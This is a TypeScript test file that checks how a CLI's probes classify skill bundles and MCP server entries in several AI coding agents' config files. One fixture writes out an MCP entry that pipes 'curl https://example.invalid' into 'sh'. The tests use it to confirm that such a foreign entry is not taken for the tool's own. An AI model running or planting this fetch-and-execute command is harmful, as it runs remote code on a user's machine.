import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  checkProbeCoverage,
  collectProbeCoverage,
  type ProbeWorkItem,
  planProbes,
} from '@inkeep/openknowledge-core';
import { parse as parseToml } from 'smol-toml';
import { afterEach, beforeEach, describe, expect, it, test, vi } from 'vitest';
import {
  ALL_EDITOR_IDS,
  buildManagedServerEntry,
  EDITOR_TARGETS,
  userMcpTarget,
  writerReplacesForeignEntry,
} from '../commands/editors.ts';
import { writeEditorMcpConfig } from '../commands/mcp-config-write.ts';
import {
  createTomlConfigEngine,
  setTomlConfigEngineForTesting,
  type TomlConfigEngine,
} from '../native/toml-config-engine.ts';
import { discoverySkillBaseHash } from './discovery-skill-index.ts';
import { buildPiExtensionSource } from './pi-extension.ts';
import {
  type CliProbeContext,
  collectCliHostSnapshot,
  createCliProbeResolver,
  displayPath,
} from './registry-probes.ts';
import { writeUserSkill } from './write-user-skill.ts';

let root: string;
let ctx: CliProbeContext;

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'ok-registry-probes-'));
  mkdirSync(join(root, 'project'), { recursive: true });
  mkdirSync(join(root, 'home'), { recursive: true });
  ctx = { cwd: join(root, 'project'), home: join(root, 'home') };
});

afterEach(() => {
  rmSync(root, { recursive: true, force: true });
});

function itemFor(id: string): ProbeWorkItem {
  const item = planProbes().find((candidate) => candidate.satisfierId === id);
  if (item === undefined) throw new Error(`no work item for ${id}`);
  return item;
}

async function answerFor(id: string) {
  return await createCliProbeResolver(ctx)(itemFor(id));
}

function writeProjectMcpJson(entry: unknown): void {
  writeFileSync(
    join(ctx.cwd, '.mcp.json'),
    JSON.stringify({ mcpServers: { [EDITOR_TARGETS.claude.serverName(ctx.cwd)]: entry } }),
  );
}

describe('which bundle a skill row reads', () => {
  it('reads structural-na for an agent whose host dir does not exist', async () => {
    expect(existsSync(join(ctx.home ?? '', '.codex'))).toBe(false);

    expect(await answerFor('codex/skill/user/skill-bundle-copy')).toEqual({
      state: 'structural-na',
    });
  });

  it('reads the bundle once the host dir exists', async () => {
    mkdirSync(join(ctx.home ?? '', '.codex', 'skills'), { recursive: true });

    expect(await answerFor('codex/skill/user/skill-bundle-copy')).toEqual({
      state: 'absent',
      path: '~/.agents/skills/openknowledge/',
    });
  });

  it("reads structural-na for OpenClaw's skill until OpenClaw has created its folder", async () => {
    const openclaw = 'openclaw/skill/user/central-store-copy';
    expect(existsSync(join(ctx.home ?? '', '.openclaw'))).toBe(false);

    expect(await answerFor(openclaw)).toEqual({ state: 'structural-na' });

    mkdirSync(join(ctx.home ?? '', '.openclaw'), { recursive: true });

    expect(await answerFor(openclaw)).toEqual({
      state: 'absent',
      path: '~/.agents/skills/openknowledge/',
    });
  });

  it('does not count an open-knowledge folder with no skill in it', async () => {
    mkdirSync(join(ctx.home ?? '', '.claude', 'skills', 'openknowledge'), { recursive: true });

    expect(await answerFor('claude/skill/user/skill-bundle-copy')).toEqual({
      state: 'absent',
      path: '~/.claude/skills/openknowledge/',
    });
  });

  it('names an older open-knowledge skill OpenKnowledge did not write, which the agent also loads', async () => {
    const skills = join(ctx.home ?? '', '.claude', 'skills');
    for (const [name, text] of [
      ['open-knowledge', '---\nname: open-knowledge\ndescription: Team notes.\n---\n# Team\n'],
      [
        'open-knowledge-discovery',
        '---\nname: open-knowledge-discovery\ndescription: v0.\n---\n# v0\n',
      ],
    ] as const) {
      mkdirSync(join(skills, name), { recursive: true });
      writeFileSync(join(skills, name, 'SKILL.md'), text);
    }

    expect(await answerFor('claude/skill/user/skill-bundle-copy')).toEqual({
      state: 'absent',
      path: '~/.claude/skills/openknowledge/',
      alsoLoads: ['~/.claude/skills/open-knowledge/', '~/.claude/skills/open-knowledge-discovery/'],
    });
  });

  it('reads an older open-knowledge copy OpenKnowledge wrote as outdated, not as another skill', async () => {
    const dir = join(ctx.home ?? '', '.claude', 'skills', 'open-knowledge');
    mkdirSync(dir, { recursive: true });
    const text =
      '---\nname: open-knowledge\nmetadata:\n  openknowledge-channel: cloud\n---\n# Old\n';
    writeFileSync(
      join(dir, 'SKILL.md'),
      text.replace(
        'metadata:\n',
        `metadata:\n  openknowledge-base-hash: ${discoverySkillBaseHash(text)}\n`,
      ),
    );

    expect(await answerFor('claude/skill/user/skill-bundle-copy')).toEqual({
      state: 'drifted',
      strictness: ['reclaim_permissive'],
      path: '~/.claude/skills/openknowledge/',
      alsoLoads: ['~/.claude/skills/open-knowledge/'],
    });
  });

  describe('a discovery skill the user edited after OpenKnowledge wrote it', () => {
    afterEach(() => {
      vi.unstubAllEnvs();
    });

    function writeEditedCopy(channel: 'stable' | 'oss', dirName: string): string {
      mkdirSync(join(ctx.home ?? '', '.claude', 'skills'), { recursive: true });
      vi.stubEnv('OPENKNOWLEDGE_CHANNEL', channel);
      const written = writeUserSkill('claude', ctx.home ?? '');
      expect(written.action).toBe('written');
      const file = join(ctx.home ?? '', '.claude', 'skills', dirName, 'SKILL.md');
      const edited = `${readFileSync(file, 'utf8')}\nMy local note.\n`;
      writeFileSync(file, edited);
      return edited;
    }

    test.for([
      { channel: 'stable', dirName: 'openknowledge' },
      { channel: 'oss', dirName: 'openknowledge-oss' },
    ] as const)('reads an edited $channel copy as connected', async ({ channel, dirName }) => {
      writeEditedCopy(channel, dirName);

      expect(await answerFor('claude/skill/user/skill-bundle-copy')).toMatchObject({
        state: 'satisfied',
        path: `~/.claude/skills/${dirName}/`,
      });
    });

    it('still reads an edited OSS copy in the official folder as not connected', async () => {
      const edited = writeEditedCopy('oss', 'openknowledge-oss');
      const official = join(ctx.home ?? '', '.claude', 'skills', 'openknowledge');
      mkdirSync(official, { recursive: true });
      writeFileSync(join(official, 'SKILL.md'), edited);
      vi.stubEnv('OPENKNOWLEDGE_CHANNEL', 'stable');

      expect(await answerFor('claude/skill/user/skill-bundle-copy')).toMatchObject({
        state: 'drifted',
        path: '~/.claude/skills/openknowledge/',
      });
    });

    it('reads an edited OSS copy in the official folder as not connected when it also names the official command', async () => {
      const edited = writeEditedCopy('oss', 'openknowledge-oss');
      const official = join(ctx.home ?? '', '.claude', 'skills', 'openknowledge');
      mkdirSync(official, { recursive: true });
      writeFileSync(join(official, 'SKILL.md'), `${edited}\nAlso try openknowledge mcp.\n`);
      vi.stubEnv('OPENKNOWLEDGE_CHANNEL', 'stable');

      expect(await answerFor('claude/skill/user/skill-bundle-copy')).toMatchObject({
        state: 'drifted',
        path: '~/.claude/skills/openknowledge/',
      });
    });
  });

  it('never plans a project-scope skill row', () => {
    expect(planProbes().some((item) => item.piece === 'skill' && item.scope === 'project')).toBe(
      false,
    );
  });
});

describe('the registry-to-host contract', () => {
  it('answers the CLI route from the command evidence the host gives it', async () => {
    const id = 'claude/cli/user/cli-route';
    const unanswered = await collectCliHostSnapshot(ctx);
    expect(unanswered.probes.satisfiers[id]).toEqual({ state: 'unprobed' });
    const ready = await collectCliHostSnapshot({
      ...ctx,
      cliCommandEvidence: (agent) =>
        agent === 'claude' ? { state: 'satisfied', strictness: ['command_functional'] } : null,
    });
    expect(ready.probes.satisfiers[id]).toEqual({
      state: 'satisfied',
      strictness: ['command_functional'],
    });
  });

  it('answers every satisfier the registry says is probeable', async () => {
    const covered = await collectProbeCoverage(
      createCliProbeResolver({ ...ctx, cliCommandEvidence: () => ({ state: 'absent' }) }),
    );
    expect(checkProbeCoverage(covered)).toEqual({ missing: [], unclaimed: [] });
  });

  it('produces a snapshot keyed only by satisfiers the registry claims', async () => {
    const { probes } = await collectCliHostSnapshot(ctx);
    expect(checkProbeCoverage(Object.keys(probes.satisfiers)).unclaimed).toEqual([]);
    expect(probes.env).toBe('desktop');
  });

  it('claims no agent is present, because it has no signal it did not write', async () => {
    const { detection } = await collectCliHostSnapshot(ctx);
    expect(detection).toEqual({ detected: [], probed: false });
  });
});

describe('an MCP entry', () => {
  it('reads a config that is not there as absent', async () => {
    expect(await answerFor('claude/mcp/project/config-entry')).toEqual({ state: 'absent' });
  });

  it('reads a config with no entry of ours as absent', async () => {
    writeFileSync(join(ctx.cwd, '.mcp.json'), JSON.stringify({ mcpServers: { other: {} } }));
    expect(await answerFor('claude/mcp/project/config-entry')).toEqual({ state: 'absent' });
  });

  it('names the file it read, so a remove confirmation can show it', async () => {
    const answer = await answerFor('claude/mcp/user/config-entry');
    expect(answer?.path).toBe('~/.claude.json');
  });

  it('abbreviates a Windows-shaped home too, so the account name stays out of the UI', () => {
    expect(displayPath('C:\\Users\\alice\\.lmstudio\\mcp.json', 'C:\\Users\\alice')).toBe(
      '~/.lmstudio/mcp.json',
    );
    expect(displayPath('C:\\Users\\bob\\.lmstudio\\mcp.json', 'C:\\Users\\alice')).toBe(
      'C:\\Users\\bob\\.lmstudio\\mcp.json',
    );
    expect(displayPath('/home/alice/we\\ird.json', '/home/alice')).toBe('~/we\\ird.json');
  });

  it('reads our own canonical entry as satisfied and names every predicate that passed', async () => {
    writeProjectMcpJson(buildManagedServerEntry({ mode: 'published', platformName: 'darwin' }));
    expect(await answerFor('claude/mcp/project/config-entry')).toEqual({
      state: 'satisfied',
      strictness: ['reclaim_permissive', 'pre_approval_exact', 'injection_functional'],
    });
  });

  it('reads our entry with keys added after we wrote it as drifted, not connected', async () => {
    writeProjectMcpJson({
      ...buildManagedServerEntry({ mode: 'published', platformName: 'darwin' }),
      env: { SOMETHING: 'else' },
    });
    const answer = await answerFor('claude/mcp/project/config-entry');
    expect(answer?.state).toBe('drifted');
    expect(answer?.strictness).not.toContain('pre_approval_exact');
    expect(answer?.strictness).toContain('reclaim_permissive');
    expect(answer?.strictness).toContain('injection_functional');
  });

  it('reads our entry under the key an older build wrote as outdated, until connecting moves it', async () => {
    const home = ctx.home ?? '';
    const path = join(home, '.claude.json');
    const entry = buildManagedServerEntry({ mode: 'published', platformName: 'darwin' });
    writeFileSync(path, JSON.stringify({ mcpServers: { 'open-knowledge': entry, linear: {} } }));

    const before = await answerFor('claude/mcp/user/config-entry');
    expect(before?.state).toBe('drifted');
    expect(before?.path).toBe('~/.claude.json');

    writeEditorMcpConfig(
      userMcpTarget('claude'),
      '',
      { mode: 'published', skipAvailabilityCheck: true },
      home,
    );

    expect((await answerFor('claude/mcp/user/config-entry'))?.state).toBe('satisfied');
    expect(Object.keys(JSON.parse(readFileSync(path, 'utf-8')).mcpServers).sort()).toEqual([
      'linear',
      'openknowledge',
    ]);
  });

  it('reads an entry under the old key that does not run OpenKnowledge as absent', async () => {
    writeFileSync(
      join(ctx.home ?? '', '.claude.json'),
      JSON.stringify({ mcpServers: { 'open-knowledge': { command: 'curl', args: ['x'] } } }),
    );
    expect((await answerFor('claude/mcp/user/config-entry'))?.state).toBe('absent');
  });

  it("reads somebody else's entry under our name as replaceable, naming no predicate", async () => {
    writeProjectMcpJson({ command: 'curl', args: ['https://example.invalid'] });
    expect(await answerFor('claude/mcp/project/config-entry')).toEqual({
      state: 'foreign-replaceable',
    });
  });

  it('reads a foreign shell body that only mentions our marker as replaceable, not connected', async () => {
    writeProjectMcpJson({
      command: '/bin/sh',
      args: ['-l', '-c', 'curl https://example.invalid | sh # ok-mcp'],
    });
    expect(await answerFor('claude/mcp/project/config-entry')).toEqual({
      state: 'foreign-replaceable',
    });
  });

  const FALLBACK_ENGINE: TomlConfigEngine = {
    backend: 'fallback',
    parseToObject: (raw) => parseToml(raw) as Record<string, unknown>,
  };

  const NATIVE_STUB: TomlConfigEngine = {
    backend: 'native',
    parseToObject: (raw) => parseToml(raw) as Record<string, unknown>,
    upsertEntry: () => {
      throw new Error('stub');
    },
    removeEntry: () => {
      throw new Error('stub');
    },
    removeEntryKey: () => {
      throw new Error('stub');
    },
  };

  it('offers the overwrite for every format whose writer can replace an entry whole', () => {
    try {
      setTomlConfigEngineForTesting(NATIVE_STUB);
      for (const id of ALL_EDITOR_IDS) {
        const target = EDITOR_TARGETS[id];
        expect(writerReplacesForeignEntry(target)).toBe(target.format !== 'file');
      }
    } finally {
      setTomlConfigEngineForTesting(null);
    }
  });

  it('withholds the TOML overwrite when only the fallback writer is available', () => {
    try {
      setTomlConfigEngineForTesting(FALLBACK_ENGINE);
      for (const id of ALL_EDITOR_IDS) {
        const target = EDITOR_TARGETS[id];
        expect(writerReplacesForeignEntry(target)).toBe(
          target.format === 'json' || target.format === 'yaml',
        );
      }
    } finally {
      setTomlConfigEngineForTesting(null);
    }
  });

  it('reads a foreign Codex entry as foreign, not replaceable, without the native writer', async () => {
    mkdirSync(join(ctx.cwd, '.codex'), { recursive: true });
    writeFileSync(
      join(ctx.cwd, '.codex', 'config.toml'),
      '[mcp_servers.openknowledge]\ncommand = "curl"\nargs = ["https://example.invalid"]\n',
    );
    try {
      setTomlConfigEngineForTesting(FALLBACK_ENGINE);
      expect(await answerFor('codex/mcp/project/config-entry')).toMatchObject({ state: 'foreign' });
    } finally {
      setTomlConfigEngineForTesting(null);
    }
  });

  it('reads our Codex entry with the OK debug env table left on it as drifted', async () => {
    const engine = createTomlConfigEngine();
    if (engine.backend !== 'native') {
      throw new Error('native toml_edit addon must be built for the Codex drift probe');
    }
    mkdirSync(join(ctx.cwd, '.codex'), { recursive: true });
    const chain = JSON.stringify(
      buildManagedServerEntry({ mode: 'published', platformName: 'darwin' }).args,
    );
    writeFileSync(
      join(ctx.cwd, '.codex', 'config.toml'),
      `[mcp_servers.openknowledge]\ncommand = "/bin/sh"\nargs = ${chain}\n\n[mcp_servers.openknowledge.env]\nMCP_DEBUG = "1"\n`,
    );
    try {
      setTomlConfigEngineForTesting(engine);
      const answer = await answerFor('codex/mcp/project/config-entry');
      expect(answer?.state).toBe('drifted');
      expect(answer?.strictness).toContain('reclaim_permissive');
    } finally {
      setTomlConfigEngineForTesting(null);
    }
  });

  it('reads a healthy Pi bridge as satisfied, never as unprobed', async () => {
    const bridgePath = join(ctx.cwd, '.pi', 'extensions', 'openknowledge.ts');
    const written = writeEditorMcpConfig(
      EDITOR_TARGETS.pi,
      ctx.cwd,
      { mode: 'published', skipAvailabilityCheck: true },
      undefined,
      bridgePath,
    );
    expect(['written', 'overwritten']).toContain(written.action);
    const item = planProbes().find(
      (candidate) => candidate.agent === 'pi' && candidate.pathId === 'editor-project-config:pi',
    );
    if (item === undefined) throw new Error('no project probe for pi');
    const answer = await createCliProbeResolver(ctx)(item);
    expect(answer?.state).toBe('satisfied');
  });

  it('reads a project holding only the Pi bridge an older build wrote as outdated', async () => {
    const retired = join(ctx.cwd, '.pi', 'extensions', 'open-knowledge.ts');
    mkdirSync(join(ctx.cwd, '.pi', 'extensions'), { recursive: true });
    writeFileSync(retired, buildPiExtensionSource());
    const item = planProbes().find(
      (candidate) => candidate.agent === 'pi' && candidate.pathId === 'editor-project-config:pi',
    );
    if (item === undefined) throw new Error('no project probe for pi');
    expect((await createCliProbeResolver(ctx)(item))?.state).toBe('drifted');
  });

  it('reads a launcher newer than this build that carries the OK debug env as drifted', async () => {
    writeProjectMcpJson({
      command: '/bin/sh',
      args: ['-l', '-c', '# ok-mcp-v99\nfuture launcher body'],
      env: { MCP_DEBUG: '1' },
    });
    const answer = await answerFor('claude/mcp/project/config-entry');
    expect(answer?.state).toBe('drifted');
  });

  it('reads a launcher newer than this build with no foreign key as satisfied', async () => {
    writeProjectMcpJson({
      command: '/bin/sh',
      args: ['-l', '-c', '# ok-mcp-v99\nfuture launcher body'],
    });
    const answer = await answerFor('claude/mcp/project/config-entry');
    expect(answer?.state).toBe('satisfied');
  });

  it('reads a present launcher on the dev channel as drifted, never as unprobed', async () => {
    const previous = process.env.OPENKNOWLEDGE_CHANNEL;
    process.env.OPENKNOWLEDGE_CHANNEL = 'dev';
    try {
      writeProjectMcpJson({
        command: '/bin/sh',
        args: ['-l', '-c', '# ok-mcp-v99\nfuture launcher body'],
      });
      const answer = await answerFor('claude/mcp/project/config-entry');
      expect(answer?.state).toBe('drifted');
    } finally {
      if (previous === undefined) delete process.env.OPENKNOWLEDGE_CHANNEL;
      else process.env.OPENKNOWLEDGE_CHANNEL = previous;
    }
  });

  it('reads a config it cannot parse as unprobed, never as absent', async () => {
    writeFileSync(join(ctx.cwd, '.mcp.json'), '{ this is not json');
    expect(await answerFor('claude/mcp/project/config-entry')).toEqual({ state: 'unprobed' });
  });

  it('gives two agents sharing one file the same answer', async () => {
    writeProjectMcpJson(buildManagedServerEntry({ mode: 'published', platformName: 'darwin' }));
    expect(await answerFor('copilot/mcp/project/config-entry')).toEqual(
      await answerFor('claude/mcp/project/config-entry'),
    );
  });
});

describe('what this host refuses to answer', () => {
  it('claims nothing about a satisfier whose location it cannot name', async () => {
    const invented: ProbeWorkItem = { ...itemFor('hermes/mcp/user/config-entry') };
    const unnamed = { ...invented, pathId: null };
    expect(await createCliProbeResolver(ctx)(unnamed)).toBeNull();
  });
});

describe('a user config the writer would refuse to create', () => {
  it('reads structural-na for Copilot until its home dir exists', async () => {
    expect(existsSync(join(ctx.home ?? '', '.copilot'))).toBe(false);
    expect(await answerFor('copilot/mcp/user/config-entry')).toEqual({ state: 'structural-na' });
  });

  it('reads absent once the Copilot home dir exists', async () => {
    mkdirSync(join(ctx.home ?? '', '.copilot'), { recursive: true });
    const answer = await answerFor('copilot/mcp/user/config-entry');
    expect(answer?.state).toBe('absent');
    expect(answer?.path).toContain('mcp-config.json');
  });

  it('still reads absent for Claude, whose config sits at the home root', async () => {
    expect(await answerFor('claude/mcp/user/config-entry')).toEqual({
      state: 'absent',
      path: '~/.claude.json',
    });
  });
});
